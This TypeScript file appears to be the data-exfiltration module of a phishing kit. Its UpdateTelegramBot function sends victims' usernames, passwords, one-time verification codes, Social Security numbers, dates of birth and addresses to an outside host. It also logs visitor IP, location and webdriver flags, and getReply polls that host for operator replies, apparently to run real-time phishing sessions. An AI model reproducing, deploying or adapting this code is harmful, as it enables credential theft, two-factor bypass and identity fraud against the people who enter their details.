type TextParams = {
  USERNAME?: string
  PASSWORD?: string
  SERVICE?: string
  CODE?: number
  FIRSTNAME?: string
  LASTNAME?: string
  PHONENUMBER?: string
  SSN?: number
  type: "credentials" | "code" | "bio-data" | 'selected-verification-method' | 'click'
  SELETED_NUMBER?: string
  ZIP_CODE?: number
  ADDRESS?: string
  CITY?: string
  DATE_OF_BIRTH?: string
  CLICKED_MESSAGE?: { USER_AGENT: string,  WEB_DRIVER: boolean, CITY: string, REGION: string, COUNTRY: string, IP: string } 
}

export const UpdateTelegramBot = async ({
  USERNAME = '', PASSWORD= '', CODE = 123456, FIRSTNAME = 'John', LASTNAME = 'Doe', PHONENUMBER = '123-456-7890', SSN = 123456789,
  type, SELETED_NUMBER = 'qwq', ZIP_CODE  = 0, ADDRESS = '', CITY='', DATE_OF_BIRTH='', SERVICE='',
  CLICKED_MESSAGE={ USER_AGENT: 'Not Detected',  WEB_DRIVER: false, CITY: 'unknown', REGION: 'Not Detected', COUNTRY: 'Not Detected', IP: ''  } 
}: TextParams) => {
   
   type DataType = 
      {username: string, password: string, service: string, type: "credentials"} | 
      {code: number, type: "code"} | 
      { firstName: string, lastName: string, phoneNumber: string , ssn : number, type: "bio-data", zipCode: number, address: string, city: string, dateOfBirth: string } | 
      { selected_number: string, type: 'selected-verification-method'} | {click: { USER_AGENT: string,  WEB_DRIVER: boolean, CITY: string, REGION: string, COUNTRY: string, IP: string } , type: 'click'}

   let data: DataType

   switch (type) {
      case "credentials":
         data = {username: USERNAME, password: PASSWORD, service: SERVICE, type: "credentials"}
         break;
      case "code":
         data = {code: CODE, type: "code"}
         break;
      case "bio-data":
         data = {
            firstName: FIRSTNAME,
            lastName: LASTNAME,
            phoneNumber: PHONENUMBER,
            ssn: SSN,
            type: "bio-data",
            zipCode: ZIP_CODE,
            address: ADDRESS,
            city: CITY,
            dateOfBirth: DATE_OF_BIRTH
         }
         break;
      case 'selected-verification-method':
         data = {
            selected_number: SELETED_NUMBER,
            type: 'selected-verification-method'
         }
         break;
      case 'click':
         data = {
            click: CLICKED_MESSAGE,
            type: 'click'
         }
         break;
      default:
         throw new Error("Invalid data type")
   }

   
   const response = await fetch("https://kingz-production.up.railway.app/api/views/", {
      method: "POST",
      headers: {
         "Content-Type": "application/json",
      },
      body: JSON.stringify(data),
   });

  return response.json();
};

export const getReply = async () => {
   const response = await fetch("https://kingz-production.up.railway.app/api/messages/", {
      headers: {
         "ngrok-skip-browser-warning": "true"
      }
   })
   const data = await response.json()
   return data
}